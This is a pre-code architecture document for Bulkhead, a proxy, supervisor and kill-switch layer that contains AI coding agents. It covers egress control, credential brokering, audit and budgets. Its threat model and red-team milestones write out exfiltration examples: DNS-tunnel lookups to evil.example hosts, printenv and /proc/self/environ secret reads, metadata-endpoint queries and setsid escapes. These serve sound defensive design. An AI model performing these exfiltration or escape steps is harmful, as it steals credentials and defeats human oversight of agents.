# Bulkhead — Architecture & Engineering Foundations

> Status: Living technical design & study notes (pre-code).
> Working rule: **Compose existing primitives; build only the missing control-plane seam.** Individual protocol and runtime deep-dives will become focused RFCs under `docs/rfcs/` as each area is studied and verified.

---

## 1. Core Thesis: One Boundary Plane, Four Capabilities

Raw execution sandboxes (OS-native process sandboxes, containers, microVMs) isolate compute, but enterprise teams adopting AI coding agents still hit four operational gaps:

1. **Network & covert-channel egress control** (DNS tunneling, raw IPs, cloud metadata endpoints).
2. **Zero-secret credential brokering** (keeping real credentials outside the agent's memory and environment, including non-Bearer protocols like AWS SigV4 and Git).
3. **Tamper-evident observability & deterministic kill switches** (out-of-band audit trails and sub-second containment).
4. **Controlled experimentation & call budgeting** (measuring model/agent call efficiency and enforcing hard external API caps across harnesses, models, and runtimes).

Rather than building four separate tools—or rewriting OS sandboxes and microVM managers from scratch—Bulkhead collapses these concerns into **one out-of-sandbox boundary plane** with narrow, swappable interfaces over existing open-source runtimes and enterprise backends:

```mermaid
flowchart LR
    subgraph Untrusted["Untrusted Sandbox (nono / microsandbox / Docker / Cloud / Internal)"]
        Agent["AI Agent Process (Claude, Codex, Internal)"]
        Work["Workspace + Placeholder Env Vars"]
    end

    subgraph Trusted["Trusted Host Boundary Plane (Bulkhead)"]
        Proxy["L7 Proxy + DNS Gate (Egress, Budgets, Credential Injection)"]
        Sup["Supervisor + Kill Switch (Lifecycle, Tripwires, Lease Revocation)"]
        Policy["Policy Engine (Allowlists, Scopes, Call Caps, Cedar/Rego)"]
        Creds["Credential Provider (Keychain / Vault / STS / OIDC)"]
        Audit["Append-Only Audit Sink (Hash-Chained JSONL / OTel)"]
    end

    subgraph External["External / Enterprise Systems"]
        LLM["LLM APIs"]
        API["GitHub / AWS / Internal APIs"]
    end

    Agent -->|"HTTP/S + DNS (No Direct Internet)"| Proxy
    Proxy --> Policy
    Proxy --> Creds
    Proxy --> Audit
    Proxy -->|"Tripwire / Budget Event"| Sup
    Sup -->|"Atomic Lease Revoke (<1ms)"| Proxy
    Sup -->|"Kill Process Tree / Stop VM"| Untrusted
    Sup --> Audit
    Proxy -->|"Real Scoped Creds"| LLM
    Proxy -->|"Real Scoped Creds"| API
```

### Why collapsing the data plane matters
- Every outbound request crosses the boundary proxy: that provides a **single choke point** for policy checks, credential injection, call-budget enforcement, and ground-truth telemetry.
- The supervisor owns both the **sandbox lifecycle** and the **proxy session lease**: terminating a misbehaving run revokes credentials *before* the process tree finishes dying.
- The CLI (`bulkhead`) is strictly the **developer interface** on top of this boundary plane, not the security boundary itself.

---

## 2. Build vs. Adopt: Don't Reinvent the Wheel

Mature open-source projects and Rust crates already solve much of the low-level isolation, proxying, DNS, and policy-evaluation plumbing. Bulkhead's rule is to **embed or wrap proven open-source components** and invest custom engineering strictly in the integration, governance, and experimentation seams that no single tool unifies.

### 2.1 Existing Open-Source Building Blocks to Adopt or Study

| Layer | Existing OSS Project / Rust Crate | License / Language | What It Already Solves | How Bulkhead Uses It |
| :--- | :--- | :--- | :--- | :--- |
| **Local OS Sandboxing** | [`nolabs-ai/nono`](https://github.com/nolabs-ai/nono) (`nono` crate) | Apache-2.0 / Rust | Kernel-enforced deny-by-default sandboxing via Linux Landlock (5.13+ FS, 6.7+ net, seccomp fallback) and macOS Seatbelt; blocks `~/.ssh`, `~/.aws`, and Mach Keychain services; exposes `CapabilitySet::block_dns()` and a hash-chained/Merkle audit recorder. | **Embed** the `nono` crate (`default-features = false`) in `bulkhead-runtime` via a single-threaded re-exec launcher with `.proxy_only(port).block_dns()` (closing macOS `mDNSResponder` DNS leaks that `nono-cli` leaves open). See [RFC-001](rfcs/001-nono-evaluation.md). |
| **Local Phantom-Token & MITM Proxy** | `nono-proxy` (part of `nolabs-ai/nono`) | Apache-2.0 / Rust | Host-side `CONNECT` domain allowlists, reverse-proxy phantom-token injection, ephemeral-CA TLS MITM (HTTP/1.1, HTTP/2, WebSocket), AWS SigV4 re-signing, SPIFFE/OAuth2, DNS-rebinding defense, and hardcoded cloud metadata blocks. | **Reference, do not embed.** Verified in [RFC-001](rfcs/001-nono-evaluation.md): `nono-proxy` lacks `<1ms` active-stream/H2 revocation on `shutdown()`, non-refilling L7 call budgets/retry metrics, fail-closed `AuditSink`, and pluggable `PolicyEngine`/`CredentialProvider` traits, while pinning `rustls = "=0.23.46"` and pulling 362+ transitive crates. Build Bulkhead's thin L7 broker seam in `bulkhead-broker` reusing its edge-case hardening patterns (validated in [RFC-004](rfcs/004-broker-budget-revocation.md)). |
| **Self-Hosted MicroVMs** | [`microsandbox`](https://github.com/microsandbox/microsandbox) (`microsandbox` crate) | Apache-2.0 / Rust | Embeddable async Rust library booting OCI images inside hardware-isolated microVMs in <100ms (KVM on Linux, Apple Hypervisor on macOS, WHP on Windows) with network policies and host secret injection. | **Embed** as Bulkhead's local/self-hosted hardware-isolation `Runtime` adapter. Do not write VMM/Firecracker plumbing. |
| **Container / K8s Egress & Cloud Sandboxes** | [`OpenSandbox`](https://open-sandbox.ai) (`components/egress/`), [`E2B`](https://github.com/e2b-dev/e2b) | Apache-2.0 | `OpenSandbox` implements `dns+nft` sidecar egress (dropping `CAP_NET_ADMIN` from the agent) + transparent TLS MITM proxy + upstream proxy chaining; `E2B` provides snapshot-warmed cloud Firecracker sandboxes. | **Wrap** as cloud/K8s `Runtime` adapters and reuse the `dns+nft` sidecar topology for Linux container runs. |
| **MITM HTTP/1, HTTP/2 & WebSocket Proxy** | [`hudsucker`](https://github.com/omjadas/hudsucker) | MIT / Apache-2.0 / Rust | Programmable Rust MITM proxy over `hyper` + `rustls` with dynamic certificate generation and HTTP/1, HTTP/2, and WebSocket interception. | **Do not adopt; build thin seam.** Audited in [RFC-002](rfcs/002-agent-tool-compatibility.md): `hudsucker v0.25.0` pulls dual crypto (`ring` + `aws-lc-rs`, `142` distinct crates), detaches `CONNECT` tasks (`graceful_shutdown()` only), reuses the CA key for leaf certs, forces `HTTP_11` in `normalize_request`, and mutates responses in `decode_response`. Build Bulkhead's thin MITM seam directly over `tokio-rustls` + `rcgen` (`aws_lc_rs`, `AKI`/`SKI`) + `hyper-util` (verified `9.3 MB`, `163` distinct normal crates / `+45` above `nono`'s `118`, `0` post-revocation chunks across `160` H1/H2 SSE streams). |
| **DNS Filtering Proxy** | [`hickory-dns`](https://github.com/hickory-dns/hickory-dns) | MIT / Apache-2.0 / Rust | Pure-Rust DNS server, resolver, and DoT/DoH/DoQ library ecosystem. | **Defer to Stage 3 (not mandatory for v0.1).** Verified in [RFC-002](rfcs/002-agent-tool-compatibility.md): proxied CLIs/SDKs (`curl`, `git`, `gh`, `node` v24 with `NODE_USE_ENV_PROXY=1`, `python3`) bypass local `getaddrinfo()` under `nono` `.block_dns()`. Use `hickory-dns` in Stage 3 for Linux `dns+nft` containers and non-HTTP protocols. |
| **Policy Engines** | [`cedar-policy`](https://github.com/cedar-policy/cedar) (AWS Cedar), [`regorus`](https://github.com/microsoft/regorus) (OPA Rego) | Apache-2.0 / MIT / Rust | Pure-Rust, zero-sidecar fine-grained authorization and OPA/Rego policy evaluation. | **Plug in** behind Bulkhead's `PolicyEngine` trait for enterprise policy-as-code compatibility. |
| **Observability & Secret Hygiene** | `opentelemetry`, `tracing`, `secrecy`, `zeroize` | MIT / Apache-2.0 / Rust | Standard OTel export, structured logging, compile-time secret redaction, and memory zeroization on drop. | **Use directly** in `bulkhead-core` and `bulkhead-watch`. |

### 2.2 Related Reference Projects to Study for Gaps & Prior Art
Before writing custom code in any area, inspect the architecture and known limitations of related OSS projects:
- `agentcage/agentcage` — defense-in-depth proxy sandbox with TLS inspection and Podman/Lima/Apple Container backends.
- `infisical/agent-vault` & `kcosr/agent-access-broker` — centralized credential brokers scoping upstream API calls for agents.
- `stashbase/agent-proxy` — lightweight local placeholder-token TLS interception proxy.
- `agentoperations/agent-access-control` — Kubernetes Gateway API + MCP gateway security layer using `AgentPolicy` CRDs.

### 2.3 What Bulkhead Actually Builds (The Missing Seam)
With isolation and low-level protocol crates adopted rather than rebuilt, Bulkhead focuses exclusively on four high-leverage layers:

1. **Unified Control Plane & Trait Contracts across Heterogeneous Runtimes:** Run the exact same policy, credential rules, and telemetry across `nono` (laptop), `microsandbox` (local microVM), Docker/`OpenSandbox`/`E2B` (CI/cloud), and internal company runners.
2. **Enterprise Identity & Non-Bearer Credential Plumbing:** A pluggable `CredentialProvider` supporting Keychain, HashiCorp Vault, OIDC federation, AWS STS/SigV4, and Git HTTPS/SSH, paired with atomic `<1ms` session lease revocation.
3. **L7 Call Budgeting, Quota Shaping & Controlled A/B Experimentation:** Ground-truth boundary measurement and enforcement to compare models, harnesses, and runtimes—including capping external API calls and measuring retry amplification and failure behavior under constraint.
4. **Cross-Runtime Adversarial Conformance Suite (`redteam/`):** A single replayable suite of hostile agent probes that verifies security invariants and benchmarks latency overhead consistently across any plugged-in runtime or internal framework.

---

## 3. Threat Model & Explicit Non-Goals

### Trust Assumptions
| Component | Trust Level | Rationale |
| :--- | :--- | :--- |
| Agent process & child tools (`bash`, `git`, `curl`, test runners) | **Untrusted** | Subject to prompt injection from issues, PR comments, dependency READMEs, or web pages ("Confused Deputy"). |
| Repository contents & workspace files | **Untrusted** | May contain malicious instructions, poisoned `.git/hooks`, or scripts designed to exfiltrate environment secrets. |
| Bulkhead supervisor, proxy, policy files, audit sink | **Trusted** | Runs outside the sandbox filesystem, network namespace, and process tree. |
| Host kernel & hypervisor | **Trusted** | Kernel or hypervisor 0-days are outside Bulkhead's scope. |

### In-Scope Threats
- **Secret exfiltration:** Agent reading env vars (`printenv`, `/proc/self/environ`), dumping tokens to stdout/logs, or sending tokens to an attacker-controlled host.
- **Credential over-use / lateral movement:** Agent using a valid token outside its intended scope (e.g., `DELETE` requests, accessing another GitHub org, querying cloud metadata `169.254.169.254`).
- **Covert egress channels:** DNS tunneling (`<encoded-secret>.attacker.com`), direct-to-IP HTTPS, IPv6 fallback, DNS-over-HTTPS (DoH), DNS-over-TLS (DoT).
- **Control tampering:** Agent editing local logs, modifying policy config, or mutating `.git/hooks` / `.github/workflows`.
- **Runaway loops & resource abuse:** Infinite API retries, excessive external calls, or detached background child processes surviving termination.

### Explicit Non-Goals (Out of Scope)
- **Preventing authorized-scope semantic mistakes:** If policy permits `POST /repos/my-org/app/pulls`, Bulkhead does not verify whether the PR code is bug-free.
- **Replacing enterprise IAM or kernel isolation:** Bulkhead composes with `nono`, `microsandbox`, containers/microVMs, and enterprise IAM; it does not write a hypervisor or replace Vault/Okta.
- **Stopping covert exfiltration through allowed channels:** If policy permits posting comments on a public repo, an agent could still paste workspace code into a comment. (Content DLP is a separate layer with distinct false-positive trade-offs.)

---

## 4. Deep Dive: Network & Egress Boundaries (L3 / L4 / L7 + DNS)

### 4.1 Why HTTP-only filtering fails
- **DNS tunneling:** Even with TCP/80 and TCP/443 blocked, standard `getaddrinfo()` lookups can exfiltrate data via subdomains (`dig 736563726574.evil.example`).
- **Direct-to-IP & IPv6 bypasses:** An allowlist enforced only on DNS is bypassed if the agent connects directly to a hardcoded IPv4/IPv6 address, or uses public DoH (`1.1.1.1:443`, `dns.google`) or DoT (port `853`).
- **Cloud metadata endpoints:** Link-local endpoints (`169.254.169.254`, AWS IPv6 `fd00:ec2::254`, ECS task metadata `169.254.170.2`, GCP `metadata.google.internal`) hand out cloud IAM credentials over plain HTTP and must be blocked unconditionally.

### 4.2 Why L4 connection counting is broken for modern APIs
HTTP/1.1 keep-alive and HTTP/2 multiplexing reuse a single TCP connection (and a single `CONNECT api.anthropic.com:443` tunnel) for dozens of sequential or concurrent API calls.
- Counting TCP connections severely under-counts actual API calls.
- Both **method/path security scoping** and **accurate call budgeting / model A/B metrics** require **L7 visibility** (individual HTTP requests, routes, and response status codes).

### 4.3 OS & Runtime Asymmetry: Enforcing "No Bypass"
Setting `HTTP_PROXY` is **advisory**, not a security boundary—any process can ignore it and open a raw socket unless the sandbox runtime physically blocks direct egress.

| Execution Environment | How Direct Egress Is Blocked | Key Caveats & Engineering Details |
| :--- | :--- | :--- |
| **Linux (Containers / Sandboxes)** | Dedicated network namespace (`CLONE_NEWNET`) with no default route, or sidecar sharing netns with `nftables` default-deny egress (`dns+nft` pattern); proxy exposed over loopback or Unix socket. | Only the sidecar/setup step holds `CAP_NET_ADMIN`; the agent drops all capabilities. Must filter both `ip` and `ip6` (`inet` table in `nftables`). Landlock network filtering requires Linux kernel 6.7+. |
| **macOS (Developer Laptops)** | Seatbelt via `nono` (`NetworkMode::ProxyOnly`) allowing network sockets *only* to the local Bulkhead proxy port or Unix domain socket. | `pf` on macOS requires root and is host-global (poor fit for an unprivileged per-session dev CLI). Seatbelt works per-process without root, though Apple marks legacy `sandbox-exec` as deprecated—isolating it behind Bulkhead's `Runtime` trait keeps macOS adaptable. |
| **MicroVMs (`microsandbox` / Firecracker)** | Guest VM has no routable external interface; all traffic exits via host-terminated networking/`vsock` routed strictly through the boundary proxy + DNS gate. | Strongest isolation: even a compromised guest kernel cannot bypass the host proxy. |

---

## 5. Deep Dive: Zero-Secret Credential Brokering

Passing `GITHUB_TOKEN`, `AWS_ACCESS_KEY_ID`, or `OPENAI_API_KEY` as environment variables into an agent process guarantees that a prompt injection can steal them. The invariant is simple to state and subtle to implement across real protocols: **real secrets never enter the sandbox's memory space.**

### 5.1 Three Brokering Patterns & Their Trade-Offs

#### Pattern A: Per-Upstream Local Reverse Proxy (No TLS MITM)
The broker (or embedded `nono-proxy`) exposes local listeners (`http://127.0.0.1:<port>/openai`, `http://127.0.0.1:<port>/github`, or Unix sockets). The agent receives:
- `OPENAI_BASE_URL=http://127.0.0.1:<port>/openai`
- `OPENAI_API_KEY=bk_ph_<session>_openai`

The broker validates the placeholder, strips it, injects the real `Authorization` header, and connects upstream over standard TLS.

- **Pros:** Zero TLS CA friction; clean SSE streaming; compatible with binaries that pin certificates; fastest safe starting point.
- **Cons:** Only covers SDKs/CLIs that respect a custom base URL (`*_BASE_URL`, `GITHUB_API_URL`). Tools with hardcoded HTTPS hostnames require Pattern B.

#### Pattern B: Ephemeral MITM TLS Forward Proxy (`tokio-rustls` + `rcgen` + `hyper-util`)
For arbitrary HTTPS clients (`curl`, `git`, `node`, `python3`, custom scripts), a plain `CONNECT` tunnel cannot inspect headers or paths:
1. At session start, mint an **ephemeral per-session root CA** in memory (`ECDSA P-256`, `BasicConstraints::Constrained(0)`, `KeyUsage::KeyCertSign`, RFC 5280 `SKI`, short session validity `now - 5m`..`now + 24h`; never reused across sessions).
2. Write the combined CA bundle (`system roots + ephemeral CA`) into a host-owned `AccessMode::Read`-only directory and inject its path into the sandbox (`SSL_CERT_FILE`, `REQUESTS_CA_BUNDLE`, `NODE_EXTRA_CA_CERTS`, `CURL_CA_BUNDLE`, `GIT_SSL_CAINFO`, `DENO_CERT`, `AWS_CA_BUNDLE`, `GRPC_DEFAULT_SSL_ROOTS_FILE_PATH`, plus `NODE_USE_ENV_PROXY=1` and `GODEBUG=netdns=go`).
3. On `CONNECT host:443`, enforce constant-time `Proxy-Authorization` (supporting preemptive Basic and keep-alive `407` challenge-response on missing credentials for `git`) and the host allowlist first. If credential-managed or L7-budgeted, dynamically mint a distinct-keypair leaf cert (`IsCa::NoCa`, `KeyUsage::DigitalSignature`, `EKU: serverAuth`, RFC 5280 `AKI`, short session validity, cached in memory), terminate TLS, serve HTTP/1.1 & HTTP/2 via `hyper-util` auto-builder bound to `SessionLease`, swap placeholders, and forward upstream.
4. For allowed hosts that need neither credential injection nor L7 budgeting, optionally support **TLS passthrough**.

- **Real failure modes verified in [RFC-002](rfcs/002-agent-tool-compatibility.md):**
  - **macOS Go `Security.framework` & custom trust stores:** On macOS, Go binaries using default system verification (`gh 2.80.0` / `go1.25.1`) call `SecTrustEvaluateWithError` and ignore `SSL_CERT_FILE`, `SSL_CERT_DIR`, and `GODEBUG=x509usefallbackroots=1` (while Linux Go honors `SSL_CERT_FILE`). Static Rust binaries using `webpki-roots` similarly ignore `SSL_CERT_FILE`. Use Pattern A (path-prefixed `*_BASE_URL` routes) for LLM SDKs and HTTP base-URL tools, and run inside a Linux microVM/container (`microsandbox`) for full macOS Go CLI (`gh`) support.
  - **Per-tool CA env vars & strict X.509:** Apple `git` ignores `SSL_CERT_FILE` (requires `GIT_SSL_CAINFO`), Node v24 ignores `SSL_CERT_FILE` (requires `NODE_EXTRA_CA_CERTS` + `NODE_USE_ENV_PROXY=1`), and OpenSSL 4.1.1 (`python3` 3.15) rejects leaf certs lacking `AuthorityKeyIdentifier`.
  - **Streaming bodies (SSE / WebSockets) & compression:** LLM APIs stream compressed (`gzip`/`br`) Server-Sent Events (`text/event-stream`). The proxy must stream raw wire chunks untouched to the client while passively teeing chunks into a side-channel streaming decompressor + `LlmUsageExtractor`.
  - **Host/header spoofing:** Validate placeholder-to-host binding against verified TLS SNI (allowing RFC 6066 omission on IP literals), `CONNECT` authority, and HTTP `Host` / `:authority` (with case/default-port normalization, rejecting HTTP/1.1 absolute-form mismatches and HTTP/2 `:authority` vs. `Host` mismatches per RFC 9113 §8.3.1 with `400`/`403`). If an agent sends a placeholder to any unapproved host, **strip the placeholder, block the request, and fire a security tripwire**.

#### Pattern C: Non-Bearer & Signed Protocols (Where Placeholder Swap Fails)
Header string substitution only works for Bearer/API-key auth. Real enterprise workflows hit two major exceptions:

1. **AWS SigV4:**
   AWS signs requests with HMAC-SHA256 over the canonical request (method, path, query, signed headers, payload hash) using `AWS_SECRET_ACCESS_KEY`. Swapping a placeholder in transit invalidates the signature.
   - **Option 1 (Short-Lived Credential Vending):** Expose a local ECS/IMDS-compatible endpoint (`AWS_CONTAINER_CREDENTIALS_FULL_URI` + `AWS_CONTAINER_AUTHORIZATION_TOKEN`). The broker calls AWS STS `AssumeRole` with a tight inline session policy and short TTL (e.g., 15m). *Trade-off:* the temporary token enters the sandbox, bounding blast radius by TTL and IAM session policy rather than zero-secret isolation.
   - **Option 2 (SigV4 Re-Signing Proxy):** The agent signs with a dummy keypair; the proxy verifies the dummy signature and re-signs the outbound request with real/STS credentials. True zero-secret, at higher complexity (must handle `UNSIGNED-PAYLOAD` and chunked S3 uploads).

2. **Git over SSH:**
   SSH (`git@github.com:org/repo.git`) is end-to-end encrypted and opaque to HTTP proxies.
   - **Option 1 (Prefer HTTPS):** Rewrite SSH remotes to HTTPS via `GIT_CONFIG_*` (`url.https://github.com/.insteadOf=git@github.com:`) and broker GitHub credentials through the HTTP proxy with org/repo path scoping.
   - **Option 2 (Filtered SSH Agent Proxy):** Expose a restricted `SSH_AUTH_SOCK` proxy, though scoping down to specific git refs/operations is much coarser than HTTPS.

### 5.2 Placeholder Hygiene
- Format placeholders with a recognizable prefix and high-entropy random suffix per session: `bk_ph_v1_<session_short_id>_<random_128bit>`.
- Never store real credentials in plain Rust `String`s implementing `Display`/`Debug`—wrap them in `secrecy::SecretString` (zeroized on drop, redacted in logs).
- Prefer **short-lived, least-privilege upstream tokens** even inside the broker (GitHub App installation tokens scoped to one repo, OIDC-federated tokens) over static personal access tokens.

---

## 6. Deep Dive: Tamper-Evident Observability, Budgets & Kill Switches

### 6.1 Out-of-Band Tamper-Evident Audit Log
An audit log inside the agent's writable workspace can be edited or truncated by a compromised agent.
- **Location:** Written strictly by the trusted host boundary plane to a path/sink unreachable from the sandbox.
- **Format:** Structured, append-only JSONL locally, with a pluggable `AuditSink` trait for OpenTelemetry / SIEM export.
- **Local tamper evidence:** Include a monotonic sequence number (`seq`), UTC timestamp, session/experiment ID, and a **SHA-256 hash chain** (`prev_hash`, `entry_hash`) verifiable via `bulkhead audit verify`.
- **Recorded fields:** Request method, host, path, traffic class, policy rule matched, decision (`allow`, `deny`, `budget_exceeded`, `tripwire`), latency breakdown, bytes up/down, and credential *slot name* (never raw secret values).

### 6.2 Fail-Closed Semantics
- **Policy parse/load error:** Refuse to start sandbox.
- **Proxy crash or panic:** Supervisor detects exit and terminates the sandbox immediately.
- **Audit sink failure (disk full / OTel collector down):** Configurable (`audit_failure: fail_closed | buffer_bounded`). In `fail_closed` mode, once the bounded ring buffer fills, block new outbound requests rather than running blind.
- **Unknown host / missing rule:** Default-deny.

### 6.3 Atomic Two-Phase Kill Switch
Stopping a rogue agent requires two actions in strict order:

1. **Phase 1 — Logical Revocation (`< 1ms`):**
   Flip the session's atomic state to `REVOKED` inside the proxy/broker:
   - Reject all new requests immediately.
   - Drop/reset all active keep-alive and streaming sockets for the session.
   - Invalidate placeholder mappings and short-lived credential leases.
   *(Even if OS process teardown lags by hundreds of milliseconds, the agent is instantaneously deaf and credential-less.)*

2. **Phase 2 — Execution Termination (`< 200ms`):**
   Sending `SIGKILL` to the agent's root PID is insufficient—a child calling `setsid()` or double-forking survives as an orphan.
   - **Linux:** Put the sandbox in a dedicated **cgroup v2** and write `1` to `cgroup.kill` (kernel-atomic kill of the entire process hierarchy, zero fork-bomb race). Fallback: PID namespace teardown.
   - **macOS:** Spawn as a new process group leader (`setpgid(0, 0)`) and signal the group (`kill(-pgid, SIGKILL)`). *Documented macOS caveat:* an unprivileged child calling `setsid()` escapes the process group; running inside `microsandbox` or a container closes this gap on macOS.
   - **Containers / MicroVMs:** Invoke runtime hard-stop/destroy API (`microsandbox` stop, `docker kill`, Firecracker VM stop).

### 6.4 Security Tripwires vs. Budget Caps (Critical Distinction)
Do not conflate **security violations** with **experiment/cost budgets**:

| Mechanism | Trigger Examples | Action | HTTP Status / Signal |
| :--- | :--- | :--- | :--- |
| **Security Tripwire** | Request to `169.254.169.254`; placeholder sent to unapproved host; `>5` policy-denied egress attempts in 10s; high-entropy DNS burst; write attempt to `.git/hooks` | Immediate **Two-Phase Kill** + incident snapshot in audit log | Connection dropped / `403` + immediate session termination |
| **Budget Cap** | External API calls `> max_external_calls`; LLM turns `> max_llm_calls`; total egress bytes `> max_bytes`; wall-clock `> timeout` | Configurable per experiment: `soft_deny` (return deterministic error to observe how the model adapts) or `hard_stop` (cleanly halt run with `BUDGET_EXCEEDED`) | `429 Too Many Requests` / non-retryable `403` (with `X-Bulkhead-Budget-Exhausted`) or clean run termination |

**Subtlety — SDK Retry Amplification:**
Standard SDKs (`anthropic`, `openai`, `botocore`, `octokit`) automatically retry `429` and `5xx` responses with exponential backoff.
- Counting budget-cap retries against a security tripwire makes normal SDK behavior look like an attack.
- Returning `429` without a retry ceiling can stall a run in multi-minute backoff loops.
- **Design rule:** Track `raw_requests` vs. `budget_rejected_requests` separately, let experiments configure whether budget exhaustion returns `429`, non-retryable `403`, or `hard_stop`, and record **retry amplification** as a first-class metric.

---

## 7. Deep Dive: Controlled A/B Experimentation & Model/Harness Benchmarking

Because the boundary plane observes all outbound L7 traffic outside the agent process, it doubles as a **zero-instrumentation measurement harness**—giving ground-truth, apples-to-apples comparisons across models, agents, runtimes, and constraints without relying on self-reported metrics.

### 7.1 Experiment Dimensions
- **Models:** Compare call efficiency on identical tasks (which model solves a task in 6 API calls vs. 22?).
- **Constraint sensitivity:** Measure task success rate, latency, and degradation as `max_external_calls` tightens (`unlimited` vs. `20` vs. `10` vs. `5`).
- **Runtimes / Sandboxes:** Benchmark `nono` vs. `microsandbox` vs. Docker vs. an internal company runner on startup time, p99 proxy overhead, and red-team conformance pass rate.
- **Policy / Credential Backends:** Compare built-in rules vs. Cedar/Rego or local credentials vs. STS/Vault latency.

### 7.2 Boundary-Captured Metrics Schema
Every run emits a summary keyed by `(experiment_id, arm, trial_id, model, harness, runtime, policy_hash)`:
- **Call counts by traffic class:**
  - `llm_api_calls` (classified by host/route, e.g., `/v1/messages`, `/v1/responses`, `/v1/chat/completions`)
  - `external_api_calls` (GitHub, AWS, package registries, internal APIs)
  - `dns_queries` (allowed vs. denied, unique FQDNs)
  - `policy_denied_calls` & `budget_rejected_calls`
- **Efficiency & resilience:**
  - `retry_amplification` (repeated requests following `429`/`403`/`5xx`)
  - `bytes_egress` / `bytes_ingress` per host class
  - `wall_clock_ms` vs. `upstream_wait_ms` vs. `proxy_overhead_ms` (p50, p95, p99)
  - `termination_reason` (`completed`, `budget_exceeded`, `tripwire_killed`, `timeout`, `error`)

### 7.3 Avoiding Measurement Bias
- **Identical starting state:** Execute each trial on a clean git worktree or snapshot so prior edits or caches don't skew later arms.
- **Isolate proxy overhead:** Timestamp `t_recv_from_agent`, `t_send_upstream`, `t_first_byte_upstream`, and `t_finish_to_agent` per request.
- **Deterministic traffic classification:** Map hosts/paths to logical classes (`llm`, `scm`, `cloud`, `registry`, `internal`) in policy so `max_calls(class=external)` does not accidentally count LLM inference turns unless configured to.

---

## 8. Developer Experience as an Architectural Constraint

Security tooling fails in practice when developers bypass it due to opaque friction:

1. **Legible Failure:**
   Every blocked or budget-capped response returns structured headers (`X-Bulkhead-Event-Id`, `X-Bulkhead-Rule`, `X-Bulkhead-Reason`) and emits a clear host-side line:
   ```text
   [bulkhead] BLOCKED event=42 rule=gh-org-scope: DELETE api.github.com/repos/other-org/x
   ```
2. **Audit-Only / Shadow Mode (`mode: audit` vs. `mode: enforce`):**
   Wrap an existing workflow in `audit` mode first to record every *would-block* event and measure baseline API call counts before flipping to `enforce`.
3. **Blueprints Come Last:**
   Start with **one minimal declarative policy file** (15–25 lines of TOML/YAML) as a forcing function for v0.1. Build reusable blueprints (`python-dev`, `ci-pr-agent`, cloud workflow generators) only after the broker, kill switch, and runtime contracts prove themselves.

---

## 9. Rust Workspace Architecture & Staged Learning Plan

### Why Rust fits
- **Single static binary:** Zero runtime dependencies for local CLI usage and minimal container/microVM sidecars.
- **Native integration with the strongest OSS building blocks:** `nono`, `microsandbox`, `tokio-rustls`, `rcgen`, `hyper`, `hickory-dns`, `cedar-policy`, and `regorus` are all Rust crates.
- **Compiler-enforced boundaries:** A Cargo workspace enforces dependency direction at compile time, traits formalize swappable adapters, and `secrecy::SecretString` prevents accidental secret leakage in logs.

### Target Cargo Workspace Layout
```text
bulkhead/
├── Cargo.toml                  # Workspace manifest
├── docs/
│   ├── ARCHITECTURE.md         # This document (threat model, build-vs-adopt, invariants)
│   └── rfcs/                   # Per-topic design decisions & spike results
├── crates/
│   ├── bulkhead-core/          # Domain types, SecretString wrappers, Traits (zero I/O)
│   ├── bulkhead-policy/        # Schema parser, rule evaluator, budget state machine (+ Cedar/Rego adapters)
│   ├── bulkhead-broker/        # Proxy + MITM + cred injection (`tokio-rustls` + `rcgen` + `hyper-util`; + `hickory-dns` in Stage 3)
│   ├── bulkhead-watch/         # Supervisor, cgroup/pgid kill switch, hash-chained audit sink (+ OTel)
│   ├── bulkhead-runtime/       # Pluggable adapters (nono, microsandbox, Docker/OpenSandbox, cloud, internal)
│   └── bulkhead-cli/           # Thin UX entrypoint (`run`, `audit`, `bench`, `redteam`)
├── redteam/                    # Adversarial conformance tests run *inside* the boundary
└── blueprints/                 # Added last, once contracts stabilize
```

### Core Trait Boundaries
Keep `bulkhead-core` free of concrete network/OS dependencies and define four narrow traits:
- `Runtime`: prepares isolation boundary, launches command with proxy/env wiring, exposes handle for atomic termination.
- `CredentialProvider`: resolves a named credential slot into a scoped, short-lived `SecretString` or signing capability (Keychain <-> Vault <-> AWS STS <-> internal broker).
- `PolicyEngine`: evaluates `(RequestMeta, SessionState) -> Decision { Allow, Deny(RuleId), BudgetExceeded(LimitId), Tripwire(TriggerId) }` (built-in <-> Cedar <-> Rego).
- `AuditSink`: persists immutable `AuditEvent` records (hash-chained JSONL <-> OTel <-> SIEM).

### Staged Implementation & Rust Learning Sequence

| Stage | Goal | Existing Crates Used | Rust Concepts Exercised | Verification Milestone |
| :--- | :--- | :--- | :--- | :--- |
| **Stage 0: Contract & Threat Model** | Finalize RFCs, minimal policy schema, and `bulkhead-core` traits/types. | `serde`, `thiserror`, `secrecy`, `zeroize` | Ownership, enums, error handling, Cargo workspaces. | Deterministic policy parser & rule evaluation unit tests. |
| **Stage 1: Supervisor, Audit & Kill Switch** | Spawn untrusted command in process group / cgroup, stream hash-chained out-of-band JSONL audit log, kill entire tree on timeout/trigger. | `nix` (or Linux cgroup v2), `sha2`, `tracing` | `std::process`, Unix signals, channels, file durability. | Red-team test: agent forks a detached child; kill switch terminates tree in `<200ms` and `audit verify` passes. |
| **Stage 2: Reverse-Proxy Broker & Call Budgeter** | Local HTTP reverse proxy (`*_BASE_URL`) with placeholder swap, host/method/path rules, L7 call budgets (`max_calls`), and `<1ms` lease revocation. | `tokio`, `hyper` / `axum` (or evaluate embedding `nono-proxy`) | Async Rust, `Arc`/atomics, streaming HTTP bodies. | Red-team test: `printenv` + unauthorized POST blocked & revoked in `<5ms`; call-cap experiment records exact calls & retries. |
| **Stage 3: Ephemeral MITM TLS + DNS Gate** | Per-session in-memory CA for arbitrary HTTPS tools (`curl`, `git`, `node`, `python3`), HTTP/2 multiplexed revocation, and optional `hickory-dns` allowlist proxy for non-HTTP / Linux `dns+nft` flows. | `tokio-rustls`, `rcgen`, `hyper-util`, `flate2`, `brotli`, `hickory-dns` | TLS interception, HTTP/2 streams, streaming decompression, DNS packet handling. | Red-team test: `dig secret.evil.com`, raw IP `curl`, and `169.254.169.254` all fail and emit audit events; H2 SSE revokes with `0` post-revocation chunks. |
| **Stage 4: Runtime Adapters + A/B Harness** | Plug in `nono` (local OS) and `microsandbox` (local microVM), plus Docker/internal runners; build `bulkhead bench` for A/B matrices. | `nono`, `microsandbox`, `opentelemetry` | Trait objects (`dyn Runtime`), async traits, structured reports. | Same `redteam/` suite passes across >=2 runtimes; A/B report compares model call counts and behavior under tight API caps. |
